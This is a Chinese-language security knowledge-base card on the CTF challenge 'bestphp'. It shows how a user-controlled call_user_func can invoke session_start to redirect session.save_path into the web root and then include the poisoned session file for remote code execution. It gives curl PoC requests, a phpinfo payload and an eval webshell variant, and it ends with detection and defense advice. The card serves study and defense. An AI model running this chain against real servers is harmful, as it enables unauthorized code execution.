---
id: web-php-file-inclusion-bestphp-session-start-options-save-path
title: call_user_func 可控时用 session_start(options) 覆盖 save_path：把可控 Session 文件写进 open_basedir 允许的 Web 目录再包含
type: scenario
domain: web
path: web/php/file-inclusion
technique: session-start-options-save-path-include
tags:
- php
- file-inclusion
- session
- save-path
- session-start
- open-basedir
- call-user-func
- lfi
- rce
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V986
  verified_at: '2026-11-21T02:12:44+08:00'
  notes: 已对照原文及图12-17核对：bestphp open_basedir=/var/www/html:/tmp、默认session.save_path=/var/lib/php/sessions，call_user_func(function,$_GET)可调session_start且PHP7 options覆盖save_path=/var/www/html，POST name写入$_SESSION后落sess_文件，再include执行（图16 curl Set-Cookie、图17包含执行phpinfo）；机制与PoC与原文一致；文章为CTF题未给组件受影响版本，不设affected_versions；卡内核查无来源字段/原文链接/署名信息；dedup top候选.user.ini改save_path为related不同机制，保留；01-11与18-24按图片预算策略性未读，其对应场景已被既有卡（handler-mismatch-upload-progress、session-poisoning-sess-file、php-session-file-write-forge）覆盖且均已确认存在；未执行PoC。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-bestphp-session-start-options-save-path/
draft: false
kb_aliases:
- bestphp
- session_start options save_path
- bestphp
- call_user_func session_start
- session.save_path 覆盖
- open_basedir 下包含 session 文件
---

## 一句话结论

当应用存在 `call_user_func($func, $_GET)` 这类「函数名与参数数组都客户端可控」的调用，且后续有可控 `include` 时，可令 `function=session_start&save_path=/var/www/html`：PHP 7 的 `session_start(array $options)` 会用数组覆盖 `session.save_path`，把随后写入的 `sess_<PHPSESSID>` 落到 Web 根（同时位于 `open_basedir` 允许目录内）；再通过 `include` 包含该会话文件执行 `$_POST` 写进去的 PHP 代码，完成 RCE。

## 原理

- `session.save_path` 是 `PHP_INI_ALL` 配置，`session_start()` 在 PHP 7 起接受关联数组 `$options`，数组项会覆盖 php.ini 中的会话配置，键无需带 `session.` 前缀（官方文档原文）；因此 `session_start(['save_path'=>'/var/www/html'])` 等价于修改 `session.save_path`。
- 典型入口代码：
  ```php
  $func = isset($_GET['function']) ? $_GET['function'] : 'filters';
  call_user_func($func, $_GET);
  if (isset($_GET['file'])) { include $_GET['file']; }
  session_start();
  $_SESSION['name'] = $_POST['name'];
  ```
  `call_user_func('session_start', $_GET)` 把整个 `$_GET` 当作 options 传入，`save_path` 键即被采用（`function`、`file` 等未知键被忽略）。
- **open_basedir 障碍**：题目设置 `open_basedir=/var/www/html:/tmp`，而默认 `session.save_path=/var/lib/php/sessions` 不在允许范围，直接 include 会被拒。把 save_path 改到 `/var/www/html` 后，会话文件既在 `open_basedir` 允许目录内、又可被 Web/包含访问，从而绕开限制。
- 同一请求末尾 `$_SESSION['name']=$_POST['name']` 把攻击者 PHP 代码写入会话；请求结束时 PHP 序列化会话并写盘为 `sess_<PHPSESSID>`（内容形如 `name|s:15:"<?=phpinfo();?>";`）。
- 第二个请求用 `include` 包含该文件：序列化前缀只是普通文本输出，`<?= ... ?>` 会被 PHP 解析执行。
- `session_save_path()` 也能改路径，但只接受字符串；当可控参数只有数组（`call_user_func` 传入 `$_GET`）时，`session_start($options)` 是唯一可行的改写方式。

## 触发条件

- 存在客户端可控的任意函数调用，且参数为数组（`call_user_func($func, $_GET)`、`call_user_func_array` 等），或其它能把攻击者数组传给 `session_start` 的入口。
- PHP 7+（`session_start` 支持 options 参数）。
- 应用会把用户输入写入 `$_SESSION`，且存在用户可控的 `include`/`require` 路径。
- `open_basedir` 限制默认会话目录，但允许 Web 根或其它可写目录；攻击者可通过响应头设置/保持 `PHPSESSID`。
- 会话文件对 Web 进程可写，包含路径可访问。

## 利用步骤

1. 查看 phpinfo/报错确认 `open_basedir` 与默认 `session.save_path`（本文 `/var/www/html:/tmp` 与 `/var/lib/php/sessions`）。
2. 第一个请求调用 `session_start` 覆盖 save_path，同时 POST 写入 payload：
   `POST /bestphp.php?function=session_start&save_path=/var/www/html`，body `name=<?=phpinfo();?>`；记录响应 `Set-Cookie: PHPSESSID=...`。
3. 服务器把会话写到 `/var/www/html/sess_<PHPSESSID>`，内容包含 payload。
4. 第二个请求包含该文件：
   `GET /bestphp.php?function=filters&file=/var/www/html/sess_<PHPSESSID>`，PHP 代码执行（phpinfo/webshell）。
5. 若 payload 需更隐蔽，可写入 `<?php eval($_POST[0]);?>` 等短代码，后续按普通包含点利用。

## PoC

```bash
# 1) 覆盖 save_path 并把 payload 写入 $_SESSION
curl -v -X POST -d 'name=<?=phpinfo();?>' \
  'http://target/bestphp.php?function=session_start&save_path=/var/www/html'
# 响应 Set-Cookie: PHPSESSID=6girvqg88f50ncfcbnao45apip

# 2) 包含 Web 目录下的 session 文件
curl 'http://target/bestphp.php?function=filters&file=/var/www/html/sess_6girvqg88f50ncfcbnao45apip'
# 响应输出 phpinfo，证明会话文件被包含执行
```

```text
会话文件内容示例（包含时前缀被当普通文本输出，PHP 段执行）：
name|s:15:"<?=phpinfo();?>";
```

## 变体与关联

- 变体：改 save_path 的方式还有 `.user.ini`（见关联卡）、`session_save_path()`、框架会话配置注入；本质都是让会话文件落到可包含位置。
- 变体：`call_user_func` 的参数也可用 `HTTP_*` 等其他超全局数组；只要能把 `save_path` 键带进 session_start 的 options 即可。
- 变体：会话文件写入后也可用 `phar://`/`php://filter` 等包装器或条件竞争在 cleanup 前包含。
- 关联：[[web-php-file-inclusion-user-ini-session-save-path-webshell]]（.user.ini 改写 save_path，机制不同）。
- 关联：[[web-php-file-inclusion-session-poisoning-sess-file]]（应用写 $_SESSION 后包含默认路径会话文件）。
- 关联：[[web-php-deserialization-session-handler-mismatch-upload-progress-inject]]（无 $_SESSION 赋值时用 upload_progress 写会话）。
- 影响边界：需要 PHP 7+ 与可控的 session_start options 入口；若应用已固定 save_path/禁用 include 参数，链不成立。

## 检测与防御

- 检测：请求参数中出现 `function=session_start`、`save_path=`、`file=` 组合；Web 根目录出现 `sess_<PHPSESSID>` 文件；include 参数指向会话文件。
- 检测：`call_user_func`/`call_user_func_array` 的参数是否来自超全局数组；审计可被调用的函数是否包括 `session_start`。
- 防御：禁止把用户输入作为回调函数名或 options 数组；使用白名单映射函数名，`call_user_func` 只允许固定回调。
- 防御：`session.save_path` 固定为 Web 根之外目录；在 php.ini/FPM 池中禁止 `ini_set('session.save_path')` 类覆盖；`open_basedir` 覆盖会话目录与上传目录；`session.use_strict_mode=1`。
- 防御：`include` 参数使用白名单/映射，禁止直接拼接用户输入。
